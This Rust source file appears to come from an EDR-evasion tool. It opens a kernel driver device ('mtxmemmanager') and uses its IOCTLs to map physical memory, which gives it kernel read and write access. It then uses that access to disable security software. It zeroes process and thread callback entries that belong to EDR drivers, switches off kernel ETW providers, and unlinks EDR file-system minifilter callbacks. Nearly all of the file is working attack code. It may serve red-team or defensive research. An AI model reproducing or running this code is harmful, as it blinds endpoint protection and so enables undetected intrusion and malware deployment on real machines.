use std::ffi::CString;
use std::ptr::null_mut;
use std::ptr;

use winapi::ctypes::c_void;
use winapi::shared::ntdef::HANDLE;
use winapi::um::errhandlingapi::GetLastError;
use winapi::um::fileapi::{CreateFileA, OPEN_EXISTING};
use winapi::um::handleapi::{CloseHandle, INVALID_HANDLE_VALUE};
use winapi::um::winnt::{
    FILE_ATTRIBUTE_NORMAL, FILE_SHARE_READ, FILE_SHARE_WRITE, GENERIC_READ, GENERIC_WRITE,
};
use winapi::um::ioapiset::DeviceIoControl;

use crate::mem::{self, write_qword};
use crate::km;
use crate::pdb;

#[repr(C)]
#[derive(Debug, Default)]
pub struct DbLnkLst {
    pub next_node: u64,
    pub prev_node: u64
}

#[repr(C)]
#[derive(Debug, Default)]
pub struct BuffGetPhysicalIn {
    pub addr: u64, 
    pub q2: u64,
    pub q3: u64, 
    pub q4: u64, 
}

#[repr(C)]
#[derive(Debug, Default)]
pub struct BuffGetPhysicalOut {
    pub va: u64,
    pub phys_addr: u64, 
    pub q2: u64
}

#[repr(C)]
#[derive(Debug, Default)]
pub struct BuffSendCreateIn {
    pub sec_offset: u64,
    pub map_size: u64, 
    pub eproc_addr_self: u64,
    pub q4: u64,
    pub q5: u64,
    pub q6: u64,
    pub q7: u64,
    pub q8: u64,
    pub q9: u64,
    pub win32_protect_value: u64,
}

#[repr(C)]
#[derive(Debug, Default)]
pub struct BuffSendCreateOut {
    pub q1: u64,
    pub q2: u64, 
    pub q3: u64,
    pub q4: u64,
    pub q5: u64,
    pub base_va_of_mapped_pg: u64,
    pub q7: u64,
    pub q8: u64,
    pub q9: u64,
    pub q10: u64,
    pub q11: u64,
    pub q12: u64,
}


/// Opens a handle to the device and returns it
pub fn get_driver_handle() -> Result<HANDLE, u32> {
    let cstr_device_name =
        CString::new("\\\\.\\GLOBALROOT\\Device\\mtxmemmanager").expect("CString conversion failed");

    unsafe {
        let h_device = CreateFileA(
            cstr_device_name.as_ptr(),
            GENERIC_READ | GENERIC_WRITE,
            FILE_SHARE_READ | FILE_SHARE_WRITE,
            null_mut(),
            OPEN_EXISTING,
            FILE_ATTRIBUTE_NORMAL,
            null_mut(),
        );

        if h_device.is_null() || h_device == INVALID_HANDLE_VALUE {
            let err = GetLastError();
            eprintln!("[-] Failed to open handle to device. Error code: {}", err);
            Err(err)
        } else {
            Ok(h_device)
        }
    }
}


/// Sends an IOCTL to the driver to get the physical address of a VA
pub unsafe fn ioctl_get_pa_from_va(
    va_to_query: u64
) -> Result<u64, i32> {  // Changed return type to return the physical address or error
    // Check if the handle is valid
    let h_device;
    match get_driver_handle() {
        Ok(handle) => {
            h_device = handle;
        }
        Err(err) => {
            eprintln!("[-] Could not get handle, error: {}. Did not start service...exiting.", err);
            std::process::exit(-1);
        }
    }

    // Input buffer with proper initialization to match C code
    let mut input = BuffGetPhysicalIn {
        addr: va_to_query,
        q2: 0x4242424242424242,  // Match the C code values
        q3: 0x4343434343434343,
        q4: 0x4444444444444444,
    };
    let mut output = BuffGetPhysicalOut::default();
    
    let mut bytes_returned: u32 = 0;  // Add bytes returned parameter

    let success = unsafe {
        DeviceIoControl(
            h_device,
            0x222018,                                    // IOCTL physical mapping code
            &mut input as *mut _ as *mut c_void,        // Fixed pointer casting
            std::mem::size_of::<BuffGetPhysicalIn>() as u32,    // Use actual struct size
            &mut output as *mut _ as *mut c_void,       // Fixed pointer casting  
            std::mem::size_of::<BuffGetPhysicalOut>() as u32,   // Use actual struct size
            &mut bytes_returned,                        // Pass bytes returned
            ptr::null_mut(),
        )
    };

    // Close dat handle
    unsafe {
        if !h_device.is_null() {
            CloseHandle(h_device);
        }
    }

    // Fixed the success check logic - DeviceIoControl returns non-zero on SUCCESS
    if success == 0 {
        let err = unsafe { GetLastError() };
        eprintln!("[-] DeviceIoControl failed. GetLastError = {}", err);
        return Err(err as i32);
    } else {
        return Ok(output.phys_addr);  // Return the physical address
    }
}


/// Sends an IOCTL to the driver to map a physical page
pub unsafe fn ioctl_map_physical_memory_pg(
    physical_addr_to_map: u64,
) -> Result<u64, i32> {  

    // Get handle first
    let h_device;
    match get_driver_handle() {
        Ok(handle) => {
            h_device = handle;
        }
        Err(err) => {
            eprintln!("[-] Could not get handle, error: {}. Did not start service...exiting.", err);
            std::process::exit(-1);
        }
    }

    // Now we need current EPROCESS
    let self_eproc;
    if let Some(eprocess_ptr) = crate::km::get_process_info() {
        self_eproc = eprocess_ptr as u64;
        //println!("[+] Current EPROCESS: 0x{:016X}", eprocess_ptr as usize);
    } else {
        println!("[-] Failed to get EPROCESS address. Exiting as this is a prerequisite...");
        std::process::exit(-1);
    }



    // Input buffer with proper initialization to match C code
    let mut input = BuffSendCreateIn {
        sec_offset: physical_addr_to_map,
        map_size: 0x1000,
        eproc_addr_self: self_eproc,
        q4: 0x44444444,
        q5: 0x55555555,
        q6: 0x66666666,
        q7: 0x00000001,     // must be this to sink appropriately
        q8: 0x88888888,
        q9: 0x99999999,
        win32_protect_value: 0xaaaaa
    };
    let mut output = BuffSendCreateOut::default();   // initialize to 0s
    
    let mut bytes_returned: u32 = 0;  // Add bytes returned parameter

    let success = unsafe {
        DeviceIoControl(
            h_device,
            0x222004,                                           // IOCTL physical mapping code
            &mut input as *mut _ as *mut c_void,                // Fixed pointer casting
            0x100,    // Use actual struct size
            &mut output as *mut _ as *mut c_void,               // Fixed pointer casting  
            0x100,   // Use actual struct size
            &mut bytes_returned,                                // Pass bytes returned
            ptr::null_mut(),
        )
    };

    // Close handle
    unsafe {
        if !h_device.is_null() {
            CloseHandle(h_device);
        }
    }

    // Fixed the success check logic - DeviceIoControl returns non-zero on SUCCESS
    let va;
    if success == 0 {
        let err = unsafe { GetLastError() };
        eprintln!("[-] DeviceIoControl failed. GetLastError = {}", err);
        return Err(err as i32);
    } else {
        va = output.base_va_of_mapped_pg;
        //println!("[+] Mapped physical page 0x{:x} at VA: 0x{:x}", physical_addr_to_map, va);
        return Ok(va);  // Return the physical address
    }
}



/// Read & disable EDR callbacks
pub fn nerf_cb(base_address: u64, cb_type: &str) -> windows::core::Result<Vec<u64>> {
    println!("[>] Enumerating {} callback at: 0x{:16X}", cb_type, base_address);

    let result = Vec::with_capacity(0x40);

    for i in 0..0x40 {
        // Calculate the address for the i-th qword
        let addr = base_address + (i * std::mem::size_of::<u64>()) as u64;

        // Re-use your read_qword function
        let value = mem::read_qword(addr)?;
        if value != 0 {
            let func_addr = mem::read_qword(value & 0xfffffffffffffff8)?;
            let drv_name: String;
            match km::find_driver_name_from_addr(func_addr) {
                Some(drv) => {
                    drv_name = drv; // take ownership of the String
                },
                None => {
                    println!("[-] Could not find driver name for address 0x{:16X}", func_addr);
                    drv_name = String::from(""); // fallback
                }
            }
            println!(
                "[|]   [0x{:16X}]: 0x{:16X} [{}]",
                addr, func_addr, drv_name
            );
            if km::is_driver_name_matching_edr(&drv_name) {
                println!("[|]                             `-> matches EDR: {}. Removing...", drv_name);
                write_qword(addr, 0x00)?;
            }
        }
    }

    Ok(result)
}


/// Read & disable a km ETW provider
pub fn nerf_etw_prov(
    prov_addr: u64, prov_name: &str, guid_offset: u64, prov_offset: u64
) -> windows::core::Result<u64> {
    println!("[>] Checking ETW provider {} at: 0x{:16X}", prov_name, prov_addr);

    let reg_entry = mem::read_qword(prov_addr)?;
    let guid_entry = mem::read_qword(reg_entry + guid_offset)?;
    let mut enable_info = mem::read_dword(guid_entry + prov_offset)?;

    if enable_info == 0x1 {
        println!("[*] Current {} provider enabled status: 0x{:x}. Disabling!", prov_name, enable_info);
        mem::write_dword(guid_entry + prov_offset, 0x0)?;
        enable_info = mem::read_dword(guid_entry + prov_offset)?;
    } else if enable_info > 0x1 {
        println!("[-] Error: {} provider is neither 0 or 1 (status: 0x{:x})", prov_name, enable_info);
    }

    Ok(enable_info as u64) // wrap the success in Ok()
}


/// Read & disable an EDR file system minifilter
pub fn nerf_fs_miniflts(fm_base: u64, offsets: pdb::FmOffsets) -> windows::core::Result<()> {
    // frame_list_header = fltmgr_base + FltGlobals + _GLOBALS_FrameList + _FLT_RESOURCE_LIST_HEAD_rList;
    let frame_list_header: u64 = fm_base 
        + offsets.flt_globals 
        + offsets.globals_framelist 
        + offsets.flt_resource_list_head_rlist;


    let mut current_frame_shifted = mem::read_qword(frame_list_header)?;
    println!("[|] Frame list header at [0x{:16x}]: 0x{:16x}", frame_list_header, current_frame_shifted);

    while current_frame_shifted != frame_list_header {
        let current_frame = current_frame_shifted - offsets.fltp_frame_links;
        
        println!("[|]   Walking minifilter frame at _FLTP_FRAME: 0x{:016x}", current_frame);
        
        let filter_list_header = current_frame 
            + offsets.fltp_frame_registeredfilters
            + offsets.flt_resource_list_head_rlist;

        let mut current_filter_shifted = mem::read_qword(filter_list_header)?;
        
        while current_filter_shifted != filter_list_header {
            //println!("[|]     Current filter: 0x{:16x}", current_filter_shifted);
            current_filter_shifted = mem::read_qword(current_filter_shifted)?;
            let current_filter = current_filter_shifted - offsets.flt_object_primarylink;

            // Get driver info
            let driver_object = mem::read_qword(current_filter + offsets.flt_filter_driverobject)?;
            let driver_init = mem::read_qword(driver_object + offsets.driver_object_driverinit)?;

            let drv_name;
            match km::find_driver_name_from_addr(driver_init) {
                Some(drv) => {
                    drv_name = drv; // take ownership of the String
                },
                None => {
                    drv_name = String::from(""); // fallback
                }
            }
            
            // If it matches an EDR, walk & remove
            if km::is_driver_name_matching_edr(&drv_name) {
                println!("[|]     - [0x{:16x}] Current _FLT_FILTER matches EDR: {}. Walking...", driver_init, drv_name);
                let instance_list_header = current_filter 
                    + offsets.flt_filter_instancelist 
                    + offsets.flt_resource_list_head_rlist;
                
                let mut current_instance_shifted = mem::read_qword(instance_list_header)?;
                while current_instance_shifted != instance_list_header {
                    let current_instance = current_instance_shifted - offsets.flt_instance_filterlink;
                    let cb_nodes_array = current_instance + offsets.flt_instance_callbacknodes;
                    println!("[|]       - [{}] _FLT_INSTANCE 0x{:16x} with callback nodes at: 0x{:16x}", drv_name, current_instance, cb_nodes_array);

                    let mut num_cb_nodes = 0;
                    let mut num_cb_nodes_unlinked = 0;
                    let max_cb_nodes = 50;
                    while num_cb_nodes < max_cb_nodes {
                        let cb_node_ptr = mem::read_qword(cb_nodes_array + (num_cb_nodes * 0x8))?;
                        if cb_node_ptr != 0 {
                            // Valid callback entry
                            //println!("[|]         [DEBUG] Callback node: 0x{:16x}", cb_node_ptr);

                            let prev_node = mem::read_qword(cb_node_ptr + 0x8)?;
                            let next_node = mem::read_qword(cb_node_ptr + 0x0)?;
                            //let prev_node_next = mem::read_qword(prev_node + 0x0)?;
                            //let prev_node_prev = mem::read_qword(prev_node + 0x8)?;
                            //let next_node_next = mem::read_qword(next_node + 0x0)?;
                            //let next_node_prev = mem::read_qword(next_node + 0x8)?;
                            
                            /* DEBUG: print the node doubly linked list
                            println!("[*]             PRE:       [Prev]       -        [This]     -       [Next]");
                            println!("[|]                 0x{:16x} - 0x{:16x} - 0x{:16x}", prev_node, cb_node_ptr, next_node);
                            println!("[|]                 ------------------   ------------------   ------------------");
                            println!("[|]                 0x{:16x} - 0x{:16x} - 0x{:16x}", prev_node_next, next_node, next_node_next);
                            println!("[|]                 0x{:16x} - 0x{:16x} - 0x{:16x}", prev_node_prev, prev_node, next_node_prev);
                            */

                            // Now, unlink the list:
                            let next_node_blink = next_node + 0x8;
                            let prev_node_flink = prev_node + 0x0;
                            mem::write_qword(next_node_blink, prev_node)?;
                            mem::write_qword(prev_node_flink, next_node)?;

                            /* DEBUG: print the node doubly linked list (again)
                            let prev_node2 = mem::read_qword(cb_node_ptr + 0x8)?;
                            let prev_node_next2 = mem::read_qword(prev_node + 0x0)?;
                            let prev_node_prev2 = mem::read_qword(prev_node + 0x8)?;
                            let next_node2 = mem::read_qword(cb_node_ptr + 0x0)?;
                            let next_node_next2 = mem::read_qword(next_node + 0x0)?;
                            let next_node_prev2 = mem::read_qword(next_node + 0x8)?;
                            println!("[*]             POST:      [Prev]       -        [This]     -       [Next]");
                            println!("[|]                 0x{:16x} - 0x{:16x} - 0x{:16x}", prev_node2, cb_node_ptr, next_node2);
                            println!("[|]                 ------------------   ------------------   ------------------");
                            println!("[|]                 0x{:16x} - 0x{:16x} - 0x{:16x}", prev_node_next2, next_node2, next_node_next2);
                            println!("[|]                 0x{:16x} - 0x{:16x} - 0x{:16x}", prev_node_prev2, prev_node2, next_node_prev2);
                            */
                            
                            // Increment our counter
                            num_cb_nodes_unlinked += 1;
                        }
                        
                        num_cb_nodes += 1;
                    }

                    println!("[+]         Removed {} callbacks from this instance", num_cb_nodes_unlinked);

                    // Get the next one before the loop check
                    current_instance_shifted = mem::read_qword(current_instance_shifted)?;
                }
                
            }

        }
        
        // Get the next one before the loop check
        current_frame_shifted = mem::read_qword(current_frame_shifted)?;
    }


    Ok(())
}